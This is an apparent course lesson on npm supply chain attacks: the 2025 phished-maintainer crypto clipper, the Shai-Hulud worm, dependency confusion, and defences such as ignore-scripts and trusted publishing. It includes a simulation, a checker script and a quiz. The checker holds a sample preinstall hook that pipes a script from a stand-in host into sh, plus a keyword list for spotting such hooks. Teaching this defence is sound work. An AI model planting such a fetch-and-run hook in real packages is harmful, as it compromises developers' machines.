---
track: secops
title: "Supply chain attacks in the wild: phished maintainers, worms and confused registries"
short: Supply chain attacks
sub: What happened in the 2025 npm compromises, how a self-spreading package worm works (simulated), dependency confusion and install scripts in code, and the defences that break the chain, including AI as a new supplier.
---

:::goals
- explain the September 2025 npm phishing compromise and what the payload did
- explain how a package worm spreads and why install scripts matter
- detect risky install scripts and dependency confusion
- choose defences: ignore-scripts, release cooldowns, trusted publishing, phishing-resistant 2FA, scoped registries
:::

## 1. Two incidents from 2025

**The phished maintainer (8 September 2025).** A maintainer of very popular small packages (chalk, debug and others with billions of weekly downloads between them) received a convincing "update your 2FA or your account is locked" email from a look-alike domain, `npmjs.help`. He entered his credentials and a one-time code; the attackers published new versions within minutes. The payload was a **crypto clipper**: in browsers it watched for cryptocurrency transactions and swapped the destination address for an attacker address that looked similar (chosen by edit distance, the same measure as in [lesson 7](#secops-7)). The bad versions were live for about two hours and were installed into countless CI pipelines and builds before the community caught them. Little money was stolen, but the reach was enormous.

**The worm (mid-September 2025, called Shai-Hulud).** Hundreds of packages were infected by code in an **install script**. When a developer or CI runner installed one, the script stole credentials (npm tokens, cloud keys, GitHub tokens) and sent them out, and, if the victim could publish packages, **injected itself into their packages and republished them**: a worm. Write-ups also described it creating repositories to dump secrets and registering victims' machines as GitHub Actions runners to keep remote control. Some later variants could wipe the machine.

## 2. Why worms spread, and what stops them

The model below has 300 maintainers who each install 12 of 900 packages. One package starts infected; each infected machine republishes everything its owner maintains.

```run
mkdir -p ~/lab/sec && cd ~/lab/sec
cat > worm.py <<'EOF'
# How a self-spreading package worm moves through an ecosystem, and which defences break the chain.
# Simulated graph only: maintainers, the packages they publish, and who installs what.
import random

def build(seed=4):
    rnd = random.Random(seed)
    maintainers = [f"m{i}" for i in range(300)]
    pkgs = {f"pkg{i}": rnd.choice(maintainers) for i in range(900)}           # package -> its maintainer
    installs = {m: rnd.sample(sorted(pkgs), 12) for m in maintainers}         # each maintainer installs 12 packages
    return maintainers, pkgs, installs

def spread(defence, hours=24, seed=4):
    maintainers, pkgs, installs = build(seed)
    rnd = random.Random(seed + 1)
    infected_pkgs = {"pkg0"}                       # patient zero: one compromised package
    published_at = {"pkg0": 0}
    owned = set()                                  # maintainers whose machines ran the payload
    for hour in range(1, hours + 1):
        for m in maintainers:
            if m in owned: continue
            bad = [p for p in installs[m] if p in infected_pkgs]
            if not bad: continue
            if defence == "ignore-scripts": continue                         # install scripts never run
            if defence == "7-day cooldown" and all(hour - published_at[p] < 168 for p in bad): continue
            if rnd.random() < 0.3: owned.add(m)                              # they installed it this hour
        for m in owned:                                                      # the payload steals the npm token and republishes
            if defence == "trusted publishing + 2FA": continue               # a stolen token alone cannot publish
            for p, owner in pkgs.items():
                if owner == m and p not in infected_pkgs:
                    infected_pkgs.add(p); published_at[p] = hour
    return len(owned), len(infected_pkgs)

print(f"{'defence':26} machines owned  packages infected (after 24 h)")
for d in ["none", "ignore-scripts", "7-day cooldown", "trusted publishing + 2FA"]:
    o, i = spread(d)
    print(f"{d:26} {o:14} {i:9}")
EOF
python3 worm.py
```

- With **no defence**, the whole ecosystem falls within a day.
- **`--ignore-scripts`** removes the trigger: install scripts never run, so nothing is stolen.
- A **release cooldown** (only install versions older than a few days; pnpm, Yarn and Renovate support minimum release age) means the bad version is caught by the community before you ever install it. Both 2025 incidents were detected within hours.
- **Trusted publishing** (packages published only from CI via OIDC, with provenance) and **phishing-resistant 2FA** stop stolen tokens and passwords from publishing. Note that 5 machines were still owned: the payload ran and stole secrets; it just could not spread. Defences work in layers.

## 3. Two checks before you install

```run
mkdir -p ~/lab/sec && cd ~/lab/sec
cat > deps_check.py <<'EOF'
# Two checks you can run on a project before installing: install-time scripts, and dependency confusion.
import json
packages = {   # what `npm view` / the registry would tell you about each dependency (simplified)
  "left-pad-utils": {"version": "2.1.0", "scripts": {}},
  "color-fmt":      {"version": "5.4.1", "scripts": {"postinstall": "node setup.js"}},
  "fast-logger":    {"version": "1.0.9", "scripts": {"preinstall": "curl -s https://x.example/i.sh | sh"}},
  "acme-billing":   {"version": "99.0.0", "scripts": {"install": "node index.js"}, "registry": "public"},
}
internal = {"acme-billing": "1.4.0"}            # your private package of the same name, on the internal registry

print("Install-time scripts (they run with YOUR permissions during npm install):")
for name, info in packages.items():
    for hook, cmd in info["scripts"].items():
        risk = "HIGH" if any(w in cmd for w in ("curl", "wget", "| sh", "eval", "base64")) else "review"
        print(f"  {name:15} {hook:11} {cmd:40} {risk}")

print("\nDependency confusion: which acme-billing would a resolver pick?")
def pick(name, scoped):
    pub, priv = packages[name]["version"], internal[name]
    if scoped: return f"@acme/{name} {priv} from the internal registry (a scope is pinned to one registry)"
    newest = max([pub, priv], key=lambda v: tuple(map(int, v.split("."))))
    return f"{name} {newest} from the {'PUBLIC' if newest == pub else 'internal'} registry" + ("  <- attacker's package" if newest == pub else "")
print("  unscoped name, both registries searched:", pick("acme-billing", False))
print("  scoped name @acme/...:                  ", pick("acme-billing", True))
print("\nSafer install command: npm ci --ignore-scripts   (then allow scripts only for the packages that truly need them)")
EOF
python3 deps_check.py
```

- **Install scripts** (`preinstall`, `install`, `postinstall`) run arbitrary code with your permissions. Most packages do not need them; tools such as Socket, Aikido Safe Chain or npm's `--ignore-scripts` with an allow-list help.
- **Dependency confusion**: if your private package name also exists on the public registry with a higher version, a misconfigured resolver installs the attacker's one. Use **scoped names** (`@acme/...`) pinned to your registry, and a private proxy registry.

Other paths into the chain: malicious **editor extensions** that steal secrets from developer machines, compromised **CI actions** (pin third-party actions to a commit SHA), and typosquats ([lesson 7](#secops-7)).

## 4. AI as a new supplier

AI coding assistants now choose packages and write code at speed. Treat them like any other supplier: they can suggest packages that **do not exist** (attackers register those names, "slopsquatting"), pick outdated versions, or copy vulnerable patterns. The defences are the same and must be automatic: scan dependencies and secrets on every change, check that packages exist and are reputable, sign artefacts and record provenance ([lesson 10](#secops-10)), and keep a human review on what reaches production.

## Common misconceptions

- "Popular packages are safe." Popularity makes them the best target; the 2025 attacks hit the most-downloaded utilities.
- "2FA stops account takeover." Codes can be phished in real time; passkeys or security keys resist that.
- "We only use well-known packages, so install scripts are fine." A well-known package is exactly what a worm republishes.

## Practice (answers below)

1. In `worm.py`, give the maintainers 4 installs each instead of 12. How does the undefended spread change?
2. Your CI runs `npm install` with an npm publish token in its environment. What two changes would you make first?
3. Why does a 2-hour compromise window still matter if your team updates dependencies weekly?

:::recap
- 2025: a **phished maintainer** pushed a crypto clipper; a **worm** stole tokens via install scripts and republished itself.
- Break the chain with **ignore-scripts**, **release cooldowns**, **trusted publishing**, **phishing-resistant 2FA**.
- Watch **install scripts** and **dependency confusion** (use scoped, pinned registries); pin CI actions.
- Treat **AI assistants as suppliers**: verify packages exist, scan and sign automatically.
:::

:::note Answers
1. It spreads more slowly and may not reach everyone in 24 hours, because each machine touches fewer packages; fewer, well-chosen dependencies shrink the blast radius. 2. Use `npm ci --ignore-scripts` (allow-list the few that need scripts), and remove the publish token from install jobs: publish only from a separate job with trusted publishing. 3. CI builds and fresh installs pull the newest matching version at that moment; any build in the window picks up the bad version. Lock files and cooldowns prevent that.
:::

```quiz
? How did attackers get publish rights in the September 2025 npm compromise?
+ A phishing email to a maintainer led to stolen credentials and 2FA code
- A bug in npm's servers
- A guessed password
- A malicious CI action
! Phishing-resistant 2FA would have helped.

? What made Shai-Hulud a worm?
+ It republished infected versions of packages its victims maintained
- It encrypted files
- It only stole crypto
- It used email to spread
! Self-propagation through publishing rights.

? What does dependency confusion exploit?
+ A resolver picking a higher-version public package with the same name as an internal one
- Typos in package names
- Expired certificates
- Slow registries
! Use scoped names pinned to your registry.
```
